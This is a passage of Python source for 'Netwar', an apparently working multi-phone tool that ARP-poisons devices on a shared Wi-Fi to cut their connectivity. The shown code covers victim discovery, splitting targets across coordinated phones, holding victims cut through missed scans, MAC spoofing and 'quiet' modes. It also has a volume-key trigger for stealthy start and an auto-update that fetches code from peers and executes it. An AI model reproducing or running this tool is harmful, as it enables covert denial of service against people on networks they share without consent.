                log("volume keys: cannot grab %s (%s)" % (path, e))
                try:
                    os.close(fd)
                except OSError:
                    pass

    def _release(self, fd):
        try:
            fcntl.ioctl(fd, EVIOCGRAB, struct.pack("i", 0))
        except OSError:
            pass
        try:
            os.close(fd)
        except OSError:
            pass
        self.fds.pop(fd, None)

    def _dispatch(self, line):
        """Run the command off this thread: go_attack/do_stop can block."""
        def work():
            try:
                reply = self.d.handle_command(line)
            except Exception as e:
                reply = "ERR %s" % e
            first = (reply or "").splitlines()[0] if reply else ""
            self.d.cmd_reply = ("vol %s  ->  %s" % (line, first))[:120]
            self.d.cmd_reply_at = time.time()
        threading.Thread(target=work, daemon=True).start()

    @staticmethod
    def _input_bin():
        """`input`, the only way to hand a grabbed key back to Android."""
        for exe in ("/system/bin/input", "input"):
            if exe.startswith("/"):
                if os.path.exists(exe):
                    return exe
            else:
                found = shutil.which(exe)
                if found:
                    return found
        return None

    def _forward(self, code):
        exe = self._input_bin()
        if not exe:
            return
        env = dict(os.environ)
        # Magisk's su gives a minimal environment; `input` is a wrapper
        # around app_process and needs these to start at all.
        env.setdefault("ANDROID_ROOT", "/system")
        env.setdefault("ANDROID_DATA", "/data")
        try:
            subprocess.Popen([exe, "keyevent", str(code)],
                             stdout=subprocess.DEVNULL,
                             stderr=subprocess.DEVNULL, env=env)
        except Exception:
            pass

    def _key(self, code, value):
        if value != 1:            # press only: ignore repeat and release
            return
        if code in (KEY_VOLUP, KEY_VOLDOWN):
            now = time.time()
            if now - self._last_press.get(code, 0.0) < 0.3:
                return
            self._last_press[code] = now
            if code == KEY_VOLUP:
                log("volume up: START")
                self._dispatch("start-all")
            else:
                log("volume down: STOP")
                self._dispatch("stop")
        elif code in KEY_FORWARD:
            self._forward(KEY_FORWARD[code])

    def run(self):
        self._devices()
        if not self.fds:
            return
        ev = struct.Struct("llHHi")   # input_event, native 32/64-bit layout
        while not self.stop_evt.is_set() and self.fds:
            try:
                ready, _, _ = select.select(list(self.fds), [], [], 0.3)
            except (OSError, ValueError):
                break
            for fd in ready:
                try:
                    data = os.read(fd, ev.size * 32)
                except BlockingIOError:
                    continue
                except OSError:
                    self._release(fd)
                    continue
                end = len(data) - (len(data) % ev.size)
                for off in range(0, end, ev.size):
                    _, _, typ, code, value = ev.unpack_from(data, off)
                    if typ == 1:                  # EV_KEY
                        self._key(code, value)
        self.stop()

    def stop(self):
        self.stop_evt.set()
        for fd in list(self.fds):
            self._release(fd)


# ---------------------------------------------------------------------------
# control socket
# ---------------------------------------------------------------------------

class Control(threading.Thread):
    @staticmethod
    def _answering(path):
        probe = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
        probe.settimeout(0.3)
        try:
            probe.connect(path)
            return True
        except OSError:
            return False
        finally:
            try:
                probe.close()
            except Exception:
                pass

    def __init__(self, daemon_ref):
        threading.Thread.__init__(self, daemon=True)
        self.daemon_ref = daemon_ref
        self.stop_evt = threading.Event()
        self.srv = None
        self.ino = None
        try:
            if os.path.exists(SOCK_PATH):
                # Never unlink a socket that something is answering on: a
                # second instance would hijack the control channel while the
                # first kept poisoning with nothing able to stop it.
                if self._answering(SOCK_PATH):
                    log("another Netwar is already running - exiting")
                    raise SystemExit(3)
                os.unlink(SOCK_PATH)
            self.srv = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
            self.srv.bind(SOCK_PATH)
            os.chmod(SOCK_PATH, 0o600)
            try:
                self.ino = os.stat(SOCK_PATH).st_ino
            except OSError:
                self.ino = None
            self.srv.listen(4)
            self.srv.settimeout(0.5)
        except OSError as e:
            log("warning: control socket disabled (%s)" % e)
            self.srv = None

    def run(self):
        if not self.srv:
            return
        while not self.stop_evt.is_set():
            try:
                conn, _ = self.srv.accept()
            except socket.timeout:
                continue
            except OSError:
                return
            try:
                conn.settimeout(5)
                fh = conn.makefile("rwb")
                line = fh.readline().decode("utf-8", "replace").strip()
                fh.write((self.daemon_ref.handle_command(line) + "\n").encode())
                fh.flush()
                conn.close()
            except Exception:
                try:
                    conn.close()
                except Exception:
                    pass

    def stop(self):
        self.stop_evt.set()
        try:
            if self.srv:
                self.srv.close()
        except Exception:
            pass
        try:
            # Only remove the socket if it is still the one we bound. When
            # restarting, the replacement daemon may already have created a
            # new one, and deleting that would leave a healthy engine with no
            # control channel - STOP would then silently do nothing.
            if os.path.exists(SOCK_PATH) and \
                    (self.ino is None or os.stat(SOCK_PATH).st_ino == self.ino):
                os.unlink(SOCK_PATH)
        except Exception:
            pass


def ctl_client(line, timeout=90.0):
    # restore/stop walk every target with several re-announcements each, which
    # legitimately takes tens of seconds on a busy subnet
    if not os.path.exists(SOCK_PATH):
        sys.stderr.write("Netwar is not running (no %s)\n" % SOCK_PATH)
        return 2
    s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
    s.settimeout(timeout)
    try:
        s.connect(SOCK_PATH)
        s.sendall((line + "\n").encode())
        buf = b""
        while b"\n" not in buf:
            chunk = s.recv(65536)
            if not chunk:
                break
            buf += chunk
    except OSError as e:
        sys.stderr.write("control error: %s\n" % e)
        return 2
    finally:
        s.close()
    sys.stdout.write(buf.decode("utf-8", "replace").rstrip("\n") + "\n")
    return 0


def esp_serial_ports():
    return sorted(glob.glob("/dev/ttyACM*") + glob.glob("/dev/ttyUSB*"))


def esp_dashboard(action="on", timeout=9.0):
    """Ask the T-Embed over USB serial to host the dashboard.

    Returns (url, detail): url is set on success, detail explains a failure.
    The firmware's serial CLI runs in its own task, so this works while the
    device sits on any screen.
    """
    if termios is None:
        return None, "serial control needs a POSIX terminal"
    ports = esp_serial_ports()
    if not ports:
        return None, ("no T-Embed on USB (plug it in with Developer Mode on, "
                      "or run the local AP with `dashboard --local`)")
    for port in ports:
        try:
            fd = os.open(port, os.O_RDWR | os.O_NOCTTY | os.O_NONBLOCK)
        except OSError:
            continue
        try:
            attrs = termios.tcgetattr(fd)
            attrs[0] = 0                      # iflag: raw
            attrs[1] = 0                      # oflag: raw
            attrs[2] = (attrs[2] & ~termios.CSIZE) | termios.CS8
            attrs[2] |= termios.CREAD | termios.CLOCAL
            attrs[3] = 0                      # lflag: no echo/canonical
            attrs[4] = attrs[5] = termios.B115200
            attrs[6][termios.VMIN] = 0
            attrs[6][termios.VTIME] = 0
            termios.tcsetattr(fd, termios.TCSANOW, attrs)
            # The firmware's USB CDC only transmits while DTR is asserted, and
            # opening the port resets the ESP32-S3: raise DTR, let it boot,
            # then ask - retrying, because the first line can land mid-boot.
            if fcntl is not None:
                try:
                    fcntl.ioctl(fd, 0x5416, struct.pack("I", 0x002))
                except Exception:
                    pass
            time.sleep(1.5)
            buf = b""
            end = time.time() + timeout
            sends, next_send = 0, 0.0
            while time.time() < end:
                if sends < 3 and time.time() >= next_send:
                    try:
                        os.write(fd,
                                 ("netwar dashboard %s\n" % action).encode())
                    except OSError:
                        pass
                    sends += 1
                    next_send = time.time() + 2.0
                try:
                    chunk = os.read(fd, 2048)
                except OSError:
                    chunk = b""
                if chunk:
                    buf += chunk
                    text = buf.decode("utf-8", "replace")
                    m = re.search(r"NETWAR DASHBOARD (ON|OFF|ERR)([^\r\n]*)",
                                  text)
                    if m:
                        if m.group(1) == "ON":
                            url = re.search(r"http://\S+", m.group(2))
                            return (url.group(0) if url
                                    else "http://10.42.0.1/"), port
                        if m.group(1) == "OFF":
                            return None, "dashboard stopped on the T-Embed"
                        return None, (m.group(2).strip()
                                      or "the T-Embed refused")
                time.sleep(0.1)
        finally:
            try:
                os.close(fd)
            except Exception:
                pass
    return None, "no reply from the T-Embed on %s" % ", ".join(ports)


def attach_loop(prompt="netwar> "):
    """Forward typed lines to a running daemon.

    Used by --attach, by START, and by a second READY tap: every Termux
    window then stays usable for commands mid-attack instead of exiting after
    one reply and swallowing everything typed into it.
    """
    if not sys.stdin.isatty():
        return 0
    log("attached to the running Netwar - type 'help', 'quit' to leave")
    while True:
        try:
            sys.stdout.write(prompt)
            sys.stdout.flush()
            line = sys.stdin.readline()
        except (KeyboardInterrupt, EOFError):
            sys.stdout.write("\n")
            return 0
        if not line:
            return 0
        line = line.strip()
        if not line:
            continue
        rc = ctl_client(line)
        if line.split()[0].lower() == "quit" and rc == 0:
            return rc


# ---------------------------------------------------------------------------
# daemon
# ---------------------------------------------------------------------------

class Ui(object):
    """Self-updating lobby/target view.

    Redraws the same block of the terminal in place (never scrolls), adapts to
    the terminal size, and paginates the target list so the screen stays clean
    whether there are 3 devices on the Wi-Fi or 200.
    """

    def __init__(self):
        self.tty = sys.stdout.isatty()
        self.width, self.height = 80, 24

    def _size(self):
        sz = terminal_size((80, 24))
        self.width = max(34, min(int(sz.columns or 80), 120))
        self.height = max(12, int(sz.lines or 24))

    @staticmethod
    def _fit(text, width):
        text = text.expandtabs(2)
        if width <= 0:
            return ""
        if len(text) > width:
            return text[:max(0, width - 1)] + "~"
        return text

    def render(self, d):
        self._size()
        w, h = self.width, self.height
        peers = d.coord.alive() if d.coord else {}
        idx, n = d.shard_params()
        tgt = sorted(d.targets, key=ipkey)
        rem = sorted(d.remote, key=ipkey)
        state = d.state.upper()
        # drop columns rather than clip them, so the layout stays readable
        narrow = w < 46
        medium = w < 62

        if w >= 50 and h >= 20:
            head = list(BANNER)
            head.append(" %s  v%s   %s" % (NAME, VERSION, state))
        else:
            head = [" %s  v%s   %s" % (NAME, VERSION, state)]
        head.append(" %s" % d.info.ip if narrow
                    else " %s  %s" % (d.info.ip, d.info.mac))
        if narrow:
            head.append(" gw %s   %d device(s)" % (d.info.gw_ip, 1 + len(peers)))
        else:
            head.append(" gw %s   shard %d/%d   devices %d   up %s"
                        % (d.info.gw_ip, idx, n, 1 + len(peers),
                           human_dur(time.time() - d.started)))
        head.append("-" * w)

        hint = (" type: stop | status | quit" if narrow
                else " type a command: stop, status, pause, resume, "
                     "cut IP, protect IP, help    |    ctrl-c quits")
        prompt = "cmd> " + getattr(d, "cmd_line", "")
        if not getattr(d, "cmd_line", "") and \
                time.time() - getattr(d, "cmd_reply_at", 0.0) < 10.0:
            prompt = "  " + getattr(d, "cmd_reply", "")
        foot = ["-" * w, hint, self._fit(prompt, w)]

        # A frame taller than the terminal scrolls on every redraw, which
        # pushes the header off screen, so the lobby and the target list get
        # only the rows that are left after the fixed parts.
        # Leave the last terminal row unused: the frame parks its cursor one
        # row below the prompt, so the bottom row is the host's.
        h -= 1
        rows = max(1, h - len(head) - len(foot))
        peer_ids = sorted(peers)
        # keep TARGETS + a target row + its count row before showing peers
        max_peers = rows - 4 - 3

        lobby = []
        if max_peers >= 0:
            shown_peers = peer_ids[:max_peers]
            if len(peer_ids) > max_peers:
                shown_peers = shown_peers[:max(0, max_peers - 1)]  # count row
            lobby = [" LOBBY"]
            me_kind = device_kind(getattr(d, "can_cut", True))
            if narrow:
                lobby.append("  * %-8s %-15s %s"
                             % (me_kind, d.info.ip, state))
                for pid in shown_peers:
                    lobby.append("    %-8s %-15s %s"
                                 % (peer_kind(peers[pid]),
                                    peers[pid].get("ip", "?"),
                                    str(peers[pid].get("state", "?")).upper()))
            else:
                lobby.append("  * %-8s %-15s %-7s %d target(s)"
                             % (me_kind, d.info.ip, state, len(tgt)))
                for pid in shown_peers:
                    p = peers[pid]
                    lobby.append("    %-8s %-15s %-7s joined %s"
                                 % (peer_kind(p), p.get("ip", "?"),
                                    str(p.get("state", "?")).upper(),
                                    d.coord.joined_ago(pid)))
            if len(peer_ids) > len(shown_peers):
                lobby.append("    ... %d more device(s)"
                             % (len(peer_ids) - len(shown_peers)))
            lobby.append("-" * w)

        # Counts only: a per-target list would fill a 200-host terminal.
        body = [" TARGETS   %d all   %d mine   %d other"
                % (len(tgt) + len(rem), len(tgt), len(rem))]

        frame = [self._fit(line, w) for line in head + lobby + body + foot][:h]
        # Position every row explicitly instead of printing newline-separated
        # lines. A host that gives an inline app a scroll region (tui-desktop)
        # scrolls the whole screen when a newline lands on the region's last
        # row, and a line exactly as wide as the terminal leaves the cursor
        # waiting to wrap; either one scatters the next frame over the screen.
        # CUP+EL also makes the frame immune to another writer (the host's
        # taskbar, the prompt echo) landing between chunks.
        out = []
        for row in range(1, self.height + 1):
            out.append("\033[%d;1H" % row)
            if row <= len(frame):
                out.append(frame[row - 1])
            out.append("\033[K")
        # Park the cursor on the row below the prompt: the input thread
        # rewrites the prompt with one cursor-up from there.
        out.append("\033[%d;1H" % min(len(frame) + 1, self.height))
        sys.stdout.write("".join(out))
        sys.stdout.flush()


class InputLine(threading.Thread):
    """A one-line command prompt that keeps working while the attack runs.

    The live view repaints the whole screen every second, so a plain input()
    call would be erased mid-typing. The terminal is put in cbreak mode
    instead and every keystroke is appended to Daemon.cmd_line, which the UI
    draws at the bottom of the frame.
    """

    def __init__(self, daemon_ref):
        threading.Thread.__init__(self, daemon=True)
        self.d = daemon_ref
        self.stop_evt = threading.Event()

    def run(self):
        try:
            fd = sys.stdin.fileno()
        except Exception:
            return
        if termios is None or tty is None or not os.isatty(fd):
            return
        try:
            old = termios.tcgetattr(fd)
        except Exception:
            return
        try:
            # TCSANOW, not the setcbreak() default TCSAFLUSH: a key typed a
            # moment before the prompt starts must not be discarded.
            try:
                tty.setcbreak(fd, termios.TCSANOW)
            except TypeError:          # older Python: no `when` argument
                tty.setcbreak(fd)
            while not self.stop_evt.is_set() and not self.d.stop_evt.is_set():
                r, _, _ = select.select([fd], [], [], 0.2)
                if not r:
                    continue
                try:
                    ch = os.read(fd, 1)
                except OSError:
                    break
                if not ch:
                    break
                if ch in (b"\r", b"\n"):
                    line = self.d.cmd_line.strip()
                    self.d.cmd_line = ""
                    if line:
                        self.d.submit_command(line)
                elif ch in (b"\x7f", b"\x08"):
                    self.d.cmd_line = self.d.cmd_line[:-1]
                elif ch == b"\x15":
                    self.d.cmd_line = ""       # ctrl-u clears the line
                elif ch == b"\x03":
                    self.d.stop_evt.set()
                    break
                elif ch == b"\x1b":
                    self._skip_escape(fd)
                    continue
                elif 32 <= ch[0] < 127:
                    if len(self.d.cmd_line) < 100:
                        self.d.cmd_line += ch.decode("ascii", "replace")
                # echo every change at once: waiting for the next full frame
                # made typing feel like one character every second or two
                self._echo()
        finally:
            try:
                termios.tcsetattr(fd, termios.TCSADRAIN, old)
            except Exception:
                pass

    def _echo(self):
        """Redraw just the prompt line, immediately after a keystroke."""
        cols = terminal_size((80, 24)).columns or 80
        line = ("cmd> " + self.d.cmd_line)[:max(1, cols - 1)]
        try:
            # The frame parks the cursor one row below the prompt: step up,
            # rewrite that line, and put the cursor back where the frame left
            # it.
            sys.stdout.write("\0337\033[A\r\033[K" + line + "\0338")
            sys.stdout.flush()
        except Exception:
            pass

    @staticmethod
    def _skip_escape(fd):
        """Consume one escape sequence (CSI/SS3) and drop it."""
        r, _, _ = select.select([fd], [], [], 0.02)
        if not r:
            return
        try:
            b = os.read(fd, 1)
        except OSError:
            return
        if b not in (b"[", b"O"):
            return
        while True:
            r, _, _ = select.select([fd], [], [], 0.02)
            if not r:
                return
            try:
                c = os.read(fd, 1)
            except OSError:
                return
            if not c or 0x40 <= c[0] <= 0x7E:
                return

    def stop(self):
        self.stop_evt.set()


class Daemon(object):
    def __init__(self, cfg):
        self.cfg = cfg
        self.info = NetInfo(cfg.get("iface"))
        self.lock = threading.Lock()
        self.targets = {}
        self.remote = {}
        self.protected = {}
        self.state_since = {}
        # ip -> when a sweep last saw it. A single missed ARP reply must not
        # release a live target (see reconcile).
        self._seen_at = {}
        self._keep_missing = float(cfg.get("keep_missing") or 90.0)
        self._kept_log = 0.0
        self.stop_evt = threading.Event()
        self.forward = ForwardCtl()
        self.fw = Firewall(self.info.iface)
        self.registry = AgentRegistry()
        self.coord = None
        self.poisoner = None
        self.control = None
        self.ra = None
        self.last_scan = 0.0
        self.started = time.time()
        self.mode = cfg.get("mode", "cut")
        self.manual_index = cfg.get("index")
        self.agents = int(cfg.get("agents") or 1)
        self.solo = bool(cfg.get("solo"))
        self.guard = not cfg.get("no_agent_guard")
        # a sensor can scan and report, but has no raw socket to cut with
        self.can_cut = bool(is_root() and not cfg.get("sensor"))
        self.spoof = MacSpoof(self.info.iface, self.info.mac,
                              enabled=not cfg.get("no_spoof"))
        self.quiet = QuietMode(enabled=not cfg.get("no_quiet"))
        self.bg = BgQuiet(enabled=not cfg.get("no_bgkill"))
        self.agent_id = cfg.get("name") or self.spoof.identity
        self.protected[self.info.ip] = "self"
        self.protected[self.info.gw_ip] = "gateway"
        for item in (cfg.get("protect") or []) + (cfg.get("except") or []):
            for ip in expand_targets(item, self.info.net):
                self.protected[ip] = "user"
        # "ready" = joined the lobby, planning but not cutting yet
        self.state = cfg.get("state") or "attack"
        self._last_ids = []
        self._last_shard = None
        self._handoff = {}
        self.start_epoch = ""
        self.ui = Ui()
        self._last_log = 0.0
        self.cmd_line = ""
        self.cmd_reply = ""
        self.cmd_reply_at = 0.0
        self.input = None
        self.updater = None
        self.hostsrv = None
        self.keys = None
        self._cands = {}
        self._fresh = {}

    # -- ownership ---------------------------------------------------------
    def shard_params(self):
        """(index, agents) - manual from CLI, else derived from membership."""
        if self.manual_index is not None:
            idx, n = int(self.manual_index), max(1, self.agents)
            # `index=1` with the default agents=1 used to mean "own
            # everything" on that phone and nothing anywhere else. A
            # half-configured manual shard falls back to the live split.
            if n >= 2 and 0 <= idx < n:
                return idx, n
            if not getattr(self, "_warned_manual", False):
                self._warned_manual = True
                log("ignoring manual shard %d/%d - using the live split"
                    % (idx, n))
        ids = (self.coord.agent_ids(cutters=True) if self.coord
               else ([self.agent_id]
                     if getattr(self, "can_cut", True) else []))
        if not ids:
            return 0, 1
        try:
            return ids.index(self.agent_id), len(ids)
        except ValueError:
            return 0, len(ids)

    def owns(self, ip):
        """Whether this phone owns `ip` in the current balanced split.

        Ownership is the position in the IP-sorted target list, not a hash
        bucket: `crc32(mac) % n` put every target of a small network in the
        same bucket, so one phone cut all three and the other two had
        nothing. Positions give three targets on three phones one each, and
        200 targets stay within one of an equal share.
        """
        if not getattr(self, "can_cut", True):
            return False
        if self.solo or not self.coord:
            return True
        idx, n = self.shard_params()
        if n <= 1:
            return True
        rank = getattr(self, "_rank", {})
        if ip not in rank:
            # not in the last sweep: keep it rather than drop a live target
            # because one ARP reply was missed
            return True
        return rank[ip] % n == idx

    def owner_of(self, ip):
        """Which agent the split currently gives this device to."""
        idx, n = self.shard_params()
        if n <= 1 or not self.coord:
            return self.agent_id
        ids = self.coord.agent_ids()
        rank = getattr(self, "_rank", {})
        if ip in rank and len(ids) == n:
            return ids[rank[ip] % n]
        return self.agent_id

    # -- discovery ---------------------------------------------------------
    def candidates(self):
        if getattr(self, "can_cut", True):
            found = arp_scan(self.info.iface, self.info.ip, self.info.mac,
                             self.info.net,
                             timeout=self.cfg.get("scan_timeout", 1.5))
        else:
            # no raw socket: ping is the only sweep an unrooted device has
            found = ping_sweep(self.info.net)
        for ip, mac in arp_neigh(self.info.iface).items():
            found.setdefault(ip, mac)
        # a sensor reports IPs without MACs; the cutters resolve them here
        if getattr(self, "can_cut", True):
            for ip, mac in list(found.items()):
                if not mac:
                    mac = resolve_mac(self.info.iface, self.info.mac,
                                      self.info.ip, ip)
                    if mac:
                        found[ip] = mac
        # This sweep's own observations. Peers fetch exactly this, not the
        # merged set: gossiping the union would keep a stale host alive
        # forever as the phones echoed it back to each other.
        self._fresh = dict(found)
        if self.coord:
            for peer in self.coord.alive().values():
                pip = peer.get("ip")
                if not pip or pip == self.info.ip:
                    continue
                for ip, mac in fetch_hosts(pip).items():
                    found.setdefault(ip, mac)
        if getattr(self, "can_cut", True):
            for ip, mac in list(found.items()):
                if not mac:
                    mac = resolve_mac(self.info.iface, self.info.mac,
                                      self.info.ip, ip)
                    if mac:
                        found[ip] = mac
        self.last_scan = time.time()

        peers = self.coord.peer_ip_macs() if self.coord else {}
        for pip in peers:
            if pip:
                self.protected[pip] = "agent"

        allow = None
        if self.cfg.get("only"):
            allow = set()
            for item in self.cfg["only"]:
                allow |= expand_targets(item, self.info.net)

        out = {}
        for ip, mac in found.items():
            if ip in self.protected or ip in peers:
                continue
            if allow is not None and ip not in allow:
                continue
            try:
                if ipaddress.ip_address(ip) not in self.info.net:
                    continue
            except ValueError:
                continue
            if mac in (ZERO_MAC, self.info.mac) or mac in peers.values():
                continue
            out[ip] = mac
        self._cands = dict(out)
        return out

    def reconcile(self):
        cands = self.candidates()

        if self.guard:
            unknown = [ip for ip, mac in cands.items()
                       if not self.registry.is_agent(ip, mac)]
            for ip, mac in probe_agents(unknown,
                                        timeout=self.cfg.get("probe_timeout", 0.6)).items():
                self.registry.remember(ip=ip, mac=mac)
                log("agent guard: %s is running Netwar - spared" % ip)
            for ip, mac in list(cands.items()):
                if self.registry.is_agent(ip, mac):
                    self.registry.remember(ip=ip, mac=mac)
                    self.protected[ip] = "agent"
                    del cands[ip]

        # Sorted by IP so every phone walks the same list and position i is
        # owned by the same shard everywhere. This is what makes the split
        # even when the network only has a handful of targets.
        order = sorted(cands, key=ipkey)
        self._rank = {ip: pos for pos, ip in enumerate(order)}
        mine, theirs = {}, {}
        grace = self.cfg.get("handoff_grace", 45.0)
        now = time.time()
        for ip in order:
            self._seen_at[ip] = now
        for ip in order:
            mac = cands[ip]
            if self.owns(ip) and mac:
                # Another phone was cutting this a moment ago. Broadcast
                # heartbeats can vanish for a few seconds in Wi-Fi power save,
                # so do not snatch its devices back until it has really been
                # gone - otherwise both phones poison the same host.
                prev = self._handoff.get(ip)
                if prev and prev[0] != self.agent_id and now - prev[1] < grace:
                    theirs[ip] = mac
                    continue
                mine[ip] = mac
                self._handoff.pop(ip, None)
            else:
                theirs[ip] = mac
                self._handoff[ip] = (self.owner_of(ip), now)

        # One ARP sweep can miss a sleeping or power-saving device. Releasing
        # it here made the victim's real gateway be re-announced seconds after
        # the cut began - a page load stalled for a second or two and then
        # worked, instead of staying blocked. Keep a target we have seen
        # recently; only a device that stays missing past keep_missing is
        # released.
        peers = self.coord.peer_ip_macs() if self.coord else {}
        allow = None
        if self.cfg.get("only"):
            allow = set()
            for item in self.cfg["only"]:
                allow |= expand_targets(item, self.info.net)
        kept = []
        for ip, mac in list(self.targets.items()):
            if ip in mine or ip in theirs or not mac:
                continue
            if now - self._seen_at.get(ip, 0.0) > self._keep_missing:
                continue
            if ip in self.protected or ip in peers or mac in peers.values():
                continue
            if allow is not None and ip not in allow:
                continue
            try:
                if ipaddress.ip_address(ip) not in self.info.net:
                    continue
            except ValueError:
                continue
            if self.guard and self.registry.is_agent(ip, mac):
                continue
            mine[ip] = mac
            kept.append(ip)
        if kept and now - self._kept_log > 60.0:
            self._kept_log = now
            log("kept %d target(s) through a missed ARP sweep" % len(kept))
        if len(self._seen_at) > 256:
            cutoff = now - 600.0
            self._seen_at = {ip: t for ip, t in self._seen_at.items()
                             if t >= cutoff}

        if not cands and self.coord and self.coord.npeers():
            now = time.time()
            if now - getattr(self, "_zero_log", 0.0) > 120.0:
                self._zero_log = now
                log("shard: no hosts visible from this phone while %d peer(s) "
                    "do - check every phone is on the same Wi-Fi"
                    % self.coord.npeers())

        added = []
        with self.lock:
            released = []
            for ip in list(self.targets):
                if ip not in mine:
                    mac = self.targets.pop(ip)
                    self.state_since[ip] = ("released", time.time())
                    if mac:
                        released.append((ip, mac))
            self.remote = dict(theirs)
            for ip, mac in mine.items():
                if ip not in self.targets:
                    self.targets[ip] = mac
                    self.state_since[ip] = ("cut", time.time())
                    added.append((ip, mac))
                elif self.targets[ip] != mac:
                    self.targets[ip] = mac
        if released and self.poisoner:
            self.poisoner.restore_many(released, rounds=4)

        if self.coord:
            self.coord.ntargets = len(self.targets)
        idx, n = self.shard_params()
        # Counts, not a row per host: a crowded Wi-Fi would otherwise scroll
        # the widget's terminal off the screen. The live view has the list.
        if added:
            log("%s: %d target(s) (+%d)  shard %d/%d"
                % ("cut" if self.state == "attack" else "plan",
                   len(self.targets), len(added), idx, n))
        log("scan: %d host(s), %d mine, %d other, shard %d/%d"
            % (len(cands), len(mine), len(theirs), idx, n))
        return added

    def guard_peers(self):
        """Release anything that turns out to be another agent, immediately."""
        if not self.guard:
            return
        peers = self.coord.peer_ip_macs() if self.coord else {}
        if peers:
            for ip, mac in peers.items():
                if mac:
                    self.registry.remember(ip=ip, mac=mac)
        bad = []
        with self.lock:
            for ip, mac in list(self.targets.items()):
                if ip in peers or (mac and mac in peers.values()) or \
                        self.registry.is_agent(ip, mac):
                    bad.append((ip, mac))
                    del self.targets[ip]
                    self.protected[ip] = "agent"
                    self.state_since[ip] = ("spared", time.time())
        if bad and self.poisoner:
            self.poisoner.restore_many(bad, rounds=6)
        for ip, _mac in bad:
            log("agent guard: %s is an agent - restored and spared" % ip)

    def enforce_shard(self):
        """Hand off anything we no longer own after the split changed.

        Membership can change without a rescan (a phone joins, or its
        heartbeats stop), so ownership is re-checked on every loop instead of
        only after an ARP sweep. This is cheap: it does nothing at all unless
        the shard actually changed.
        """
        grace = self.cfg.get("handoff_grace", 45.0)
        now = time.time()
        expired = [ip for ip, (_, t) in self._handoff.items()
                   if now - t > grace]
        if expired:
            # handed off to a phone that really is gone: take them back
            for ip in expired:
                self._handoff.pop(ip, None)
            self.last_scan = 0.0
            self._last_shard = None
        sig = self.shard_params()
        if sig == self._last_shard:
            return
        self._last_shard = sig
        # A phone left (or joined): rescan now instead of waiting up to a full
        # rescan interval, so targets it released are taken over immediately.
        self.last_scan = 0.0
        dropped = []
        with self.lock:
            for ip, mac in list(self.targets.items()):
                if not self.owns(ip):
                    if self.coord:
                        self._handoff[ip] = (self.owner_of(ip), time.time())
                    dropped.append((ip, self.targets.pop(ip)))
                    self.state_since[ip] = ("released", time.time())
        if dropped and self.poisoner:
            try:
                self.poisoner.restore_many(dropped, rounds=4)
            except Exception as e:
                log("restore of %d host(s) failed: %s" % (len(dropped), e))
        if dropped:
            log("re-split: shard %d/%d - handed off %d target(s), now %d"
                % (sig[0], sig[1], len(dropped), len(self.targets)))

    # -- status ------------------------------------------------------------
    def snapshot(self):
        with self.lock:
            return dict(self.targets), dict(self.remote)

    def status_text(self):
        t, r = self.snapshot()
        idx, n = self.shard_params()
        role = "sensor" if not getattr(self, "can_cut", True) else self.mode
        out = ["Netwar %s  STATE=%s  me=%s/%s  gw=%s  mode=%s  shard=%d/%d  peers=%d"
               % (VERSION, self.state.upper(), self.info.ip, self.info.mac,
                  self.info.gw_ip, role, idx, n,
                  self.coord.npeers() if self.coord else 0)]
        out.append("  targets: %d all   %d mine   %d other"
                   % (len(t) + len(r), len(t), len(r)))
        if self.poisoner:
            out.append("  cycles=%d  unpoisonable=%d  fwd=%s"
                       % (self.poisoner.cycles, len(self.poisoner.unpoisonable),
                          self.forward.read()))
        return "\n".join(out)

    def newer_peer(self):
        """(ip, version) of the highest-version peer, if it beats us."""
        best = None
        for p in (self.coord.alive() if self.coord else {}).values():
            ver = p.get("ver")
            if not ver:
                continue
            if version_tuple(ver) > version_tuple(VERSION):
                if best is None or version_tuple(ver) > version_tuple(best[1]):
                    best = (p.get("ip"), ver)
        return best

    def auto_update(self, wait=None):
        """Adopt a newer engine from a peer.

        At startup this waits a few seconds for the lobby to appear. The main
        loop calls it again while the daemon sits in READY, because the phone
        carrying the newer engine is often tapped READY *after* this one: the
        single startup window was the only chance, so a phone launched one
        version behind stayed behind until it was restarted by hand. Nothing
        is cut in READY, so re-execing into the lobby from there is safe.
        """
        if self.cfg.get("no_update") or self.solo or not self.coord:
            return False
        if time.time() < getattr(self, "_update_retry_at", 0.0):
            # a failed transfer must not be retried every loop tick
            return False
        if wait is None:
            wait = self.cfg.get("update_wait", 4.0)
        deadline = time.time() + wait
        while not self.stop_evt.is_set():
            peer = self.newer_peer()
            if peer:
                break
            if time.time() >= deadline:
                if wait > 0:
                    log("update: no newer engine on the Wi-Fi yet - "
                        "still checking while in the lobby")
                return False
            self.stop_evt.wait(0.25)
        else:
            return False
        ip, ver = peer
        log("update: %s announces Netwar %s (this phone has %s)"
            % (ip, ver, VERSION))
        data = fetch_engine(ip)
        new = parse_version(data or b"")
        if not data or not new or b"Netwar" not in data or \
                version_tuple(new) <= version_tuple(VERSION):
            log("update: %s did not offer a usable engine - retrying later" % ip)
            self._update_retry_at = time.time() + 30.0
            return False
        if getattr(self, "state", "ready") != "ready":
            # START landed while the engine was being fetched: re-execing now
            # would drop a live attack without restoring its hosts
            log("update: %s is available, but an attack is running - "
                "keeping this engine" % new)
            return False
        try:
            compile(data, engine_path(), "exec")
        except Exception as e:
            log("update: rejected %s from %s (%s)" % (new, ip, e))
            self._update_retry_at = time.time() + 30.0
            return False
        target = engine_path()
        tmp = target + ".new"
        try:
            with open(tmp, "wb") as f:
                f.write(data)
            os.chmod(tmp, 0o755)
            os.replace(tmp, target)
        except Exception as e:
            log("update: cannot install %s (%s)" % (new, e))
            self._update_retry_at = time.time() + 30.0
            return False
        log("update: installed %s in %s - restarting into the lobby"
            % (new, target))
        # exec keeps the PID but kills the control thread; a leftover socket
        # file would make the restarted --ready think a daemon is still there,
        # fail to connect and exit before the lobby.
        try:
            if os.path.exists(SOCK_PATH):
                os.unlink(SOCK_PATH)
        except OSError:
            pass
        try:
            os.execv(sys.executable, [sys.executable, target] + sys.argv[1:])
        except Exception as e:
            log("update: restart failed (%s)" % e)
        return True

    def watch_poisoner(self):
        """A dead poisoning thread would silently stop the cut - revive it."""
        if self.state != "attack" or self.poisoner is None:
            return
        if self.poisoner.is_alive() or self.stop_evt.is_set():
            return
        log("poisoning thread stopped unexpectedly - restarting")
        old = self.poisoner
        self.poisoner = Poisoner(self.info, self.targets, self.lock,
                                 interval=self.cfg.get("interval", 0.3),
                                 jitter=self.cfg.get("jitter", 0.1),
                                 pair_mode=self.cfg.get("pair_mode", "gateway"),
                                 on_host=self._on_arp_host)
